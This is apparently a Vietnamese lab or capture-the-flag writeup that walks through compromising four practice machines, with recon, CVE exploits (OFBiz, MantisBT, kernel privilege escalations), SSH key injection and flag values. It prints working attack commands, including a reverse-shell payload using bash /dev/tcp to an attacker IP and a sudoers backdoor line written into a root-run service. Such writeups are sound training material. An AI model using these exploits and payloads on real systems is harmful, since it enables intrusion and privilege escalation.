# Final Writeup — All Machines

> Tổng hợp 4 machine: **WEB01 · mail02 · client02 · tre**  
> Chi tiết từng máy xem file writeup riêng. File này ghi lại attack chain, CVE, mindset tổng quan.

---

## Bảng tóm tắt

| Machine | IP | OS | Initial Access | Lateral Move | Privesc | User Flag | Root Flag |
|---------|----|----|---------------|-------------|---------|-----------|-----------|
| WEB01 | 192.168.101.2 | Ubuntu | Git exposed → FTP creds | FTP SSH key injection → jdoe | SUID Python (`debug-tool`) | `WEB01{local_...}` | `WEB01{proof_...}` |
| mail02 | 192.168.111.3 | Ubuntu 20.04 | Web endpoint `/m` leak creds | — | CVE-2026-31431 (Copy Fail) | `████{mail02_local_1d0e1735660d}` | `████{mail02_proof_e1f3f8c2cbb1}` |
| client02 | 192.168.111.4 | Ubuntu | CVE-2024-38856 (OFBiz RCE) | Config creds → webops | CVE-2023-0386 (dirty clone) | `[cần điền]` | `[cần điền]` |
| tre | 192.168.116.137 | Debian 10 | CVE-2017-7615 + CVE-2019-15715 (MantisBT) | Config creds → tre SSH | Writable systemd service + `sudo shutdown` | — | `{SunCSR_Tr3_Viet_Nam_2020}` |

---

---

# Machine 1 — WEB01 (192.168.101.2)

**OS:** Ubuntu | **Stack:** Chamilo LMS, Apache, FTP, SSH

## Attack Chain

```
nmap → Port 21 (FTP), 22 (SSH), 80 (Chamilo), 8080 (Git exposed)
    ↓
Port 8080: .git/ exposed → git-dumper → git log -S "password"
    → Credentials: webdeploy / R4ngeDeploy!2026#xK
    ↓
FTP login (webdeploy) → enum /home/jdoe/.ssh/ → drwxrwxr-x (group deployers)
    → webdeploy ∈ group deployers → ghi được vào .ssh/
    ↓
Tạo SSH key pair → FTP put pubkey → /home/jdoe/.ssh/authorized_keys
    ↓
SSH as jdoe → cat ~/local.txt [USER FLAG]
    ↓
find / -perm -4000 → /home/jdoe/tools/debug-tool (Python + SUID root)
    ↓
./debug-tool -c "import os; os.setuid(0); os.system('cat /root/proof.txt')"
    → ROOT FLAG
```

## Recon

```bash
nmap -sC -sV -p- 192.168.101.2 -T4
# 22/tcp   open  ssh      OpenSSH 8.9p1
# 21/tcp   open  ftp      vsftpd 3.0.5
# 80/tcp   open  http     Apache 2.4.52 (Chamilo LMS)
# 8080/tcp open  http     Apache 2.4.52 (Git repo exposed)
```

## Initial Access — Git Repo Exposed

```bash
# Dump repo về local
git-dumper http://192.168.101.2:8080/.git/ /tmp/git-dump

# Tìm credentials trong commit history (kể cả đã xóa)
git log --all -S "password"       # tìm commit nào thêm/xóa chữ "password"
git log --all -S "R4ngeDeploy"    # tìm string cụ thể

# Kết quả:
# webdeploy / R4ngeDeploy!2026#xK
```

**Mindset:** `git log -S "keyword"` tìm được secret đã bị xóa khỏi code nhưng còn trong history.

## Lateral Move — SSH Key Injection via FTP

```bash
# FTP enum filesystem
ftp 192.168.101.2  # user: webdeploy, pass: R4ngeDeploy!2026#xK
# /home/jdoe/.ssh/ → drwxrwxr-x jdoe:deployers
# /etc/group → deployers:x:1002:jdoe,webdeploy ← webdeploy có quyền ghi!

# Inject SSH key
ssh-keygen -t ed25519 -f /tmp/pwn_key -N ""
ftp -n 192.168.101.2 << 'EOF'
quote USER webdeploy
quote PASS R4ngeDeploy!2026#xK
get /home/jdoe/.ssh/authorized_keys /tmp/auth_orig
quit
EOF
cat /tmp/pwn_key.pub >> /tmp/auth_orig
# ... put lại authorized_keys

ssh -i /tmp/pwn_key jdoe@192.168.101.2
```

**Điều kiện hoạt động:** `StrictModes no` trong `sshd_config`.

## Privesc — SUID Python Interpreter

```bash
find / -perm -4000 -type f 2>/dev/null
# -rwsr-xr-x 1 root root /home/jdoe/tools/debug-tool  ← Python SUID!

./debug-tool -c "import os; print(os.getuid(), os.geteuid())"
# 1000 0 → real UID=1000 (jdoe), effective UID=0 (root)

# Tại sao phải setuid(0) trước khi system()?
# → bash drop EUID về UID khi phát hiện SUID context
# → setuid(0) làm cho uid=euid=0 → bash không drop nữa

./debug-tool -c "import os; os.setuid(0); os.system('cat /root/proof.txt')"
```

## Flags

| | Path | Giá trị |
|-|------|---------|
| User | `/home/jdoe/local.txt` | `WEB01{local_...}` |
| Root | `/root/proof.txt` | `WEB01{proof_...}` |

---

---

# Machine 2 — mail02 (192.168.111.3)

**OS:** Ubuntu 20.04 | **Kernel:** 5.4.0-90 | **Stack:** Fake Zimbra, Postfix, Dovecot, SNMP, knockd

## Attack Chain

```
Kali thiếu route → thêm IP phụ 192.168.111.100 vào eth0
    ↓
nmap -Pn → Port 22 filtered, 25/80/110/143/161/443 open
    ↓
SNMP: snmpwalk processes → thấy /usr/sbin/knockd đang chạy
    ↓
Port knock: 7000 → 8000 → 9000 (nmap --max-retries 0)
    → Port 22 mở!
    ↓
gobuster → /m endpoint → user1:MailUser1-2026!
    ↓
SSH as user1 → cat ~/local.txt [USER FLAG]
    ↓
Enum: tất cả CVE classic đã vá (sudo 1.8.31, pkexec 0.105, kernel 5.4.0-90)
    → CVE-2026-31431 "Copy Fail" (AF_ALG splice page cache mutation)
    ↓
Upload exploit → echo "cat /root/proof.txt" | /tmp/copyfail
    → ROOT FLAG
```

## Recon & Network Setup

```bash
# Kali ở dải 116.x, target ở 111.x → cần thêm IP phụ
sudo ip addr add 192.168.111.100/24 dev eth0

# Port knock để mở SSH
nmap -Pn --max-retries 0 -p 7000 192.168.111.3
nmap -Pn --max-retries 0 -p 8000 192.168.111.3
nmap -Pn --max-retries 0 -p 9000 192.168.111.3
# (knockd config: sequence=7000,8000,9000)

# Full scan
nmap -Pn -sV -p- 192.168.111.3
# 22/tcp SSH, 25/tcp SMTP, 80/tcp HTTP, 110/tcp POP3, 143/tcp IMAP, 161/udp SNMP
```

## Initial Access — Web Credential Leak

```bash
gobuster dir -u http://192.168.111.3 -w /usr/share/wordlists/dirb/common.txt
# → /m (200)

curl http://192.168.111.3/m
# user1:MailUser1-2026!

sshpass -p 'MailUser1-2026!' ssh -o StrictHostKeyChecking=no user1@192.168.111.3
cat ~/local.txt  # USER FLAG
```

## Privesc — CVE-2026-31431 "Copy Fail"

**Cơ chế:** AF_ALG AEAD `authencesn` có in-place optimization: khi decrypt, dùng chung src/dst scatter list. Khi source là page cache của file (qua splice), kernel ghi trực tiếp vào page cache trước khi verify authentication. Dù decrypt fail (auth rejected), bytes đã được ghi — không rollback.

→ Mutate page cache của `/usr/bin/su` (giữ setuid bit trên disk) → `execve("/usr/bin/su")` load payload từ page cache → chạy với EUID=0.

**Kernel bị ảnh hưởng:** 4.14 → tháng 4/2026. Ubuntu 20.04 (5.4.0-90) nằm trong vùng bị ảnh hưởng.

```bash
# Upload exploit
sshpass -p 'MailUser1-2026!' scp \
  /home/kali/CS3/final/157/copy-fail-c/exploit \
  user1@192.168.111.3:/tmp/copyfail

# Chạy — pipe lệnh vào stdin, exploit spawn shell đọc từ stdin
sshpass -p 'MailUser1-2026!' ssh user1@192.168.111.3 \
  'chmod +x /tmp/copyfail && \
   echo "id; cat /root/proof.txt; cp /bin/bash /tmp/.rb && chmod u+s /tmp/.rb" \
   | /tmp/copyfail'

# Output:
# uid=0(root) gid=0(root) ...
# ████{mail02_proof_e1f3f8c2cbb1}
```

## CVE đã thử & thất bại

| CVE | Lý do thất bại |
|-----|---------------|
| CVE-2021-3156 Baron Samedit | sudo 1.8.31-1ubuntu1.2 đã vá |
| CVE-2021-4034 PwnKit | policykit-1 0.105-26ubuntu1.3 đã vá |
| CVE-2021-3493 OverlayFS | Kernel 5.4.0-90 > 5.4.0-73 (threshold) |
| CVE-2016-5195 DirtyCOW | Kernel 5.4.x đã vá từ lâu |
| CVE-2022-0847 DirtyPipe | Yêu cầu kernel >= 5.8 |

## Flags

| | Path | Giá trị |
|-|------|---------|
| User | `~/local.txt` | `████{mail02_local_1d0e1735660d}` |
| Root | `/root/proof.txt` | `████{mail02_proof_e1f3f8c2cbb1}` |

---

---

# Machine 3 — client02 (192.168.111.4)

**OS:** Ubuntu | **Kernel:** 5.15.0-56.62 | **Stack:** Apache OFBiz (port 8443)

## Attack Chain

```
nmap → Port 8443 (Apache OFBiz)
    ↓
CVE-2024-38856 (OFBiz pre-auth RCE) → shell as ofbiz (uid=999)
    ↓
rbash bypass (chỉ chạy lệnh ngắn, không dùng đường dẫn tuyệt đối)
    ↓
OFBiz config file → webops.user=webops / webops.password=WebOps-2026!
    → su webops (uid=1000)
    ↓
Thử nhiều privesc (PwnKit, DirtyPipe, GameOverlay đều thất bại)
    ↓
CVE-2023-0386 (dirty clone — OverlayFS setuid propagation) → root
    → cat /root/proof.txt [ROOT FLAG]
```

## Initial Access — CVE-2024-38856 (OFBiz Pre-auth RCE)

```bash
cd ~/CS3/final/client02/CVE-2024-38856_Scanner
python cve-2024-38856_Scanner.py -t https://192.168.111.4 -p 8443 -c "id" --exploit

# Output:
# [+] Status Code: 200
# uid=999(ofbiz) gid=999(ofbiz) groups=999(ofbiz)
```

## Lateral Move — Config Credentials

```bash
# Tìm trong OFBiz config (/opt/ofbiz/config/)
# webops.user=webops
# webops.password=WebOps-2026!

su webops
```

## Privesc đã thử & thất bại

| Vector | Kết quả | Lý do |
|--------|---------|-------|
| PwnKit CVE-2021-4034 | ❌ | pkexec 0.105-33 đã patch |
| DirtyPipe CVE-2022-0847 | ❌ | Kernel 5.15.0-56.62 đã patch |
| GameOverlay CVE-2023-2640 | ❌ | Kernel lưu v3 capability (rootid=1000, không apply ngoài namespace) |
| Cron writable | ❌ | Tất cả cron dirs root-owned |
| Docker/LXD | ❌ | Không có |

**Phân tích thất bại CVE-2023-2640** (xác nhận bằng xattr):
```
getxattr 'up/perl' → 0100000380000000800000000000000000000000e8030000
Bytes cuối: e8 03 00 00 = rootid=0x3E8=1000 → v3 format → không apply ra ngoài namespace
```

## Privesc thành công — CVE-2023-0386 (dirty clone)

OverlayFS setuid propagation: propagate **setuid bit** (khác CVE-2023-2640 propagate capability). Kernel 5.15.0-56 chưa patch vector này.

## Flags

| | Path | Giá trị |
|-|------|---------|
| User | `[cần điền]` | `[cần điền]` |
| Root | `/root/proof.txt` | `[cần điền]` |

---

---

# Machine 4 — tre (192.168.116.137)

**OS:** Debian 10 Buster | **Stack:** MantisBT 2.3.0, Apache, MySQL, SSH

## Attack Chain

```
nmap → Port 22 (SSH), 80 (Apache + MantisBT)
    ↓
gobuster common.txt → /cms, /info.php, /system(401)
gobuster big.txt    → /mantisbt (301)
curl X-Mantis-Version: 2.3.0
    ↓
searchsploit mantisbt → EDB-48818 (CVE-2017-7615 + CVE-2019-15715)
    ↓
nc -lvnp 4444
python3 48818.py 192.168.116.137 80 192.168.116.133 4444
    → www-data@tre shell
    ↓
cat /var/www/html/mantisbt/config/config_inc.php
    → DB creds: mantissuser / password@123AS (không reuse SSH được)
Trang admin HTTP → credentials tre:Tr3@123456A!
    ↓
ssh tre@192.168.116.137
    ↓
sudo -l → /sbin/shutdown NOPASSWD
find -writable → /usr/bin/check-system (writable, root chạy qua systemd)
    ↓
Ghi reverse shell vào /usr/bin/check-system
sudo /sbin/shutdown -r +1
    → Reboot → systemd khởi động service → payload chạy as root
    ↓
SSH lại → sudo -i → uid=0(root)
cat /root/root.txt → ROOT FLAG
```

## Recon

```bash
nmap -sV -sC -p- --min-rate 5000 192.168.116.137
# 22/tcp open ssh  OpenSSH 7.9p1
# 80/tcp open http Apache 2.4.38 (MantisBT)

# Gobuster 2 lần — common.txt không tìm ra mantisbt
gobuster dir -u http://192.168.116.137/ -w common.txt    # → /info.php, /system
gobuster dir -u http://192.168.116.137/ -w big.txt        # → /mantisbt
curl -si http://192.168.116.137/mantisbt/ | grep -i version
# X-Mantis-Version: 2.3.0
```

**Mindset:** `common.txt` (~4700 từ) không có tên app cụ thể. `big.txt` (~20000 từ) thì có. Luôn thử big.txt nếu common.txt chưa đủ.

## Initial Access — CVE-2017-7615 + CVE-2019-15715

**CVE-2017-7615** — Unauthenticated Password Reset:
```php
// Logic lỗi trong verify.php
if ($confirm_hash == '' || $t_account['confirm_hash'] == $confirm_hash)
// → truyền confirm_hash= (rỗng) → vế đầu TRUE → bypass!
```

**CVE-2019-15715** — Admin RCE via `dot_tool`:
```php
// dot_tool đọc từ DB, truyền thẳng vào shell_exec() không sanitize
shell_exec($t_dot_tool . ' -Tpng ...');  // command injection!
```

**Chain:** Reset password admin (CVE-2017-7615) → login → đổi `dot_tool` thành reverse shell (CVE-2019-15715) → trigger.

```bash
nc -lvnp 4444
python3 48818.py 192.168.116.137 80 192.168.116.133 4444
# → www-data@tre shell
```

## Lateral Move

```bash
cat /var/www/html/mantisbt/config/config_inc.php
# mantissuser / password@123AS → không SSH được

# Trang admin HTTP → credentials:
# tre / Tr3@123456A!

ssh tre@192.168.116.137
```

## Privesc — Writable Systemd Service + sudo shutdown

```bash
# 1. sudo -l → chỉ có shutdown NOPASSWD
sudo -l
# (ALL) NOPASSWD: /sbin/shutdown

# 2. Tìm file writable ngoài /tmp
find / -writable -not -path "/proc/*" -not -path "/sys/*" -not -path "/tmp/*" 2>/dev/null
# /usr/bin/check-system ← !

ls -la /usr/bin/check-system
# -rw----rw- 1 root root → others: rw → tre ghi được!

ps aux | grep check-system
# root ... /bin/bash /usr/bin/check-system ← ROOT đang chạy!
```

**Payload:**
```bash
cat > /usr/bin/check-system << 'EOF'
#!/bin/bash
echo 'tre ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers
bash -i >& /dev/tcp/192.168.116.133/5555 0>&1
while true; do sleep 60; done
EOF

sudo /sbin/shutdown -r +1
```

**Tại sao phải reboot?** Bash đã cache script vào bộ nhớ khi process khởi động. Ghi đè file lúc đang chạy không có tác dụng.

```bash
# Sau reboot — SSH lại
grep "tre ALL" /etc/sudoers  # → có!
sudo -i
cat /root/root.txt  # {SunCSR_Tr3_Viet_Nam_2020}
```

## Flags

| | Path | Giá trị |
|-|------|---------|
| Root | `/root/root.txt` | `{SunCSR_Tr3_Viet_Nam_2020}` |

---

---

# Tổng hợp — CVE & Techniques

## CVE Reference

| CVE | Tên | Ảnh hưởng | Machine |
|-----|-----|-----------|---------|
| CVE-2024-38856 | OFBiz Pre-auth RCE | Apache OFBiz | client02 |
| CVE-2026-31431 | Copy Fail (AF_ALG splice) | Kernel 4.14–4/2026 | mail02 |
| CVE-2023-0386 | OverlayFS setuid propagation | Kernel 5.15.0-56 | client02 |
| CVE-2023-2640 | OverlayFS capability (GameOverlay) | Chỉ unpatched | — (failed) |
| CVE-2019-15715 | MantisBT dot_tool RCE | MantisBT < 2.14 | tre |
| CVE-2017-7615 | MantisBT Unauth Password Reset | MantisBT 2.3–2.14 | tre |

## Checklist LPE Linux (theo thứ tự)

```bash
# 1. SUID binaries
find / -perm -4000 -type f 2>/dev/null

# 2. Sudo rights
sudo -l

# 3. File writable ngoài /tmp (quan trọng!)
find / -writable -not -path "/proc/*" -not -path "/sys/*" \
  -not -path "/tmp/*" -not -path "/run/*" 2>/dev/null

# 4. Cron jobs
cat /etc/crontab; ls /etc/cron.d/

# 5. Process root đang chạy
ps aux | grep root | grep -v "\[" | grep bash

# 6. Capabilities
getcap -r / 2>/dev/null

# 7. Kernel version → tra CVE
uname -r
```

## Mindset tổng quan

```
Recon → Enum → Foothold → Post-Exploit → Privesc
```

| Giai đoạn | Câu hỏi đặt ra |
|-----------|---------------|
| Recon | Máy đang chạy dịch vụ gì? Port nào? Version nào? |
| Enum | Có thư mục ẩn? Config file nào lộ? Git history có gì? |
| Foothold | CVE nào áp dụng được? Credential reuse? |
| Post-Exploit | User nào khác? Config file nào có creds? |
| Privesc | sudo? SUID? Writable files? Kernel CVE? |

---

*Chi tiết từng máy: `writeup-WEB01.md` · `mail02-writeup.md` · `client02.md` · `writeup_tre_v2.md`*
